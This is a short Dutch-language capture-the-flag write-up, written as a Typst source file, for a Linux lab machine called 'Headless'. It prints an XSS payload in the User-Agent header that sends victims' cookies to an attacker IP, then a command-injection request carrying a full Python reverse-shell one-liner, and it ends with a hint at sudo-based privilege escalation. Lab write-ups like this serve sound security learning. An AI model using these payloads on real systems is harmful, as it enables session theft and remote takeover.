#import "/template.typ": article

#document(
  "/writeups/headless.html",
  title: "Headless",
  date: datetime(year: 2024, month: 3, day: 28),
  keywords: ("linux", "easy"),
)[
  #show: article

  Het lijkt er op dat poort 5000 open staat. Op deze poort is een _"site will be
  live in 24d"_ melding te zien. Daarnaast is er een `/support` pagina met een
  formulier.

  Een snelle ffuf scan levert niet heel veel meer op.

  = Het formulier

  Ik zie geen _reflected_ waardes, template injection "kan" maar is lastig uit
  te zoeken. SQLI klinkt op dit moment een logischer hack maar `sqlmap` levert
  jammer genoeg niks op.

  = XSS

  Eerst had ik gekeken naar de `isAdmin` cookie maar hier niks gevonden. Wat wel
  opviel is dat bij een template injection via `{{ 7*7 }}` ik op een nieuwe
  pagina terecht kwam. Eentje met een _je bent een hacker_ melding. Hier word de
  user-agent zonder escaping in de dom gegooid. Kortom dit bied mogelijkheden
  voor XSS.

  Een call met daarbij de volgende Headers

  ```http
  POST /support HTTP/1.1
  User-Agent: <script>fetch("http://10.10....:9002/" + btoa(document.cookie))</script>

  ...
  ```

  en iets later heb ik een response:

  ```
  aXNfYWRtaW49SW1Ga2JXbHVJZy5kbXpEa1pORW02Q0swb3lMMWZiTS1TblhwSDA=

  // vertaald
  is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0
  ```

  = Foothold

  Deze waarde gebruikt als cookie header voor ffuf en hiermee vind ik een nieuwe
  pagina. Namelijk `/dashboard`. Op deze pagina kan ik een _report_ aanmaken
  waarbij een enkele `date` param opgestuurd wordt.

  Met testen hebben we hier geen directe output. Wel een mogelijke error waarbij
  soms wel en soms niet de data toont dat er iets is gebeurt. Het volgende hier
  geprobeerd.

  - SSTI met `{{ import time; time.sleep(5) }}`
  - SSTI met `import time; time.sleep(5)`
  - command injection `ls && cd`
  - command injection met een `|`

  Die laatste bleek uiteindelijk te werken. Dit gebruikt in een call om een
  shell te krijgen:

  ```http
  POST /dashboard HTTP/1.1

  date=2023-01-01;export RHOST="10.10.14.231";export RPORT=9001;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("bash")'
  ```

  = PrivEsc

  Sudo -l geeft een mooi bashscript aan die als root uit te voeren is. Dit voelt
  als een goede start voor de privesc.

  Ok dit is wel heel makkelijk. Dit script roept `./initdb.sh` aan vanuit de
  folder waar je momenteel zit. Nou tijd voor nog een revshell.
]
